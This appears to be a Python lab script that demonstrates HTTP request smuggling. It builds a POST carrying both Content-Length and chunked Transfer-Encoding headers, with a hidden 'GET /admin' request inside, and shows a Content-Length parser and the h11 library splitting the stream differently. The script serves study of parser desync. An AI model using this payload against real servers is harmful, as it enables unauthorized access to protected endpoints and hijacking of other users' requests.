import os
import sys

LAB = os.path.dirname(os.path.abspath(__file__))
H11_SRC = os.path.abspath(os.path.join(LAB, '..', '上游原文', 'h11'))
sys.path.insert(0, H11_SRC)

import h11  # noqa: E402

# One TCP stream as an attacker sends it. The front-end frames by
# Content-Length; the back-end frames by the final Transfer-Encoding
# (chunked, empty body). Content-Length covers the chunked terminator AND
# the hidden GET request, so the front-end consumes the hidden request as
# part of the POST body. The back-end ends the chunked body at 0\r\n\r\n and
# parses the remaining bytes as a second request.
SMUGGLED = (
    b'GET /admin HTTP/1.1\r\n'
    b'Host: lab\r\n'
    b'\r\n'
)
BODY = b'0\r\n\r\n' + SMUGGLED
CL = len(BODY)
RAW = (
    b'POST /upload HTTP/1.1\r\n'
    b'Host: lab\r\n'
    b'Content-Length: ' + str(CL).encode() + b'\r\n'
    b'Transfer-Encoding: chunked\r\n'
    b'\r\n'
    + BODY
)


def parse_with_content_length(raw):
    head, _, rest = raw.partition(b'\r\n\r\n')
    lines = head.split(b'\r\n')
    cl = None
    for line in lines[1:]:
        name, _, value = line.partition(b':')
        if name.strip().lower() == b'content-length':
            cl = int(value.strip())
    if cl is None:
        return [], rest
    return [(lines[0].decode('latin-1'), rest[:cl])], rest[cl:]


def h11_messages(raw):
    conn = h11.Connection(h11.SERVER)
    conn.receive_data(raw)
    out = []
    current = None
    while True:
        try:
            event = conn.next_event()
        except Exception as exc:  # noqa: BLE001
            out.append(('EXC', type(exc).__name__ + ': ' + str(exc)))
            break
        if event is h11.NEED_DATA or event is h11.PAUSED:
            break
        if isinstance(event, h11.Request):
            current = [event.method.decode() + ' ' + event.target.decode(), b'']
            out.append(current)
        elif isinstance(event, h11.Data) and current is not None:
            current[1] += event.data
        elif isinstance(event, h11.EndOfMessage):
            current = None
            # A real server answers before h11 will parse the next request.
            conn.send(h11.Response(status_code=200, headers=[(b'content-length', b'0')]))
            conn.send(h11.EndOfMessage())
            conn.start_next_cycle()
    return out


def main():
    print('raw bytes: %d, content-length: %d, hidden request bytes: %d'
          % (len(RAW), CL, len(SMUGGLED)))
    print('--- front-end view: Content-Length first ---')
    messages, remainder = parse_with_content_length(RAW)
    for start_line, body in messages:
        print('message: %s body=%r' % (start_line, body))
    print('remainder: %r' % remainder)

    print('--- back-end view: h11 with Transfer-Encoding ---')
    for item in h11_messages(RAW):
        print('message: %s body=%r' % (item[0], item[1]))

    print('--- back-end connection after front-end forwards first message + victim request ---')
    victim = b'GET /victim HTTP/1.1\r\nHost: lab\r\n\r\n'
    stream = RAW + victim
    for item in h11_messages(stream):
        print('message: %s body=%r' % (item[0], item[1]))
    return 0


if __name__ == '__main__':
    sys.exit(main())
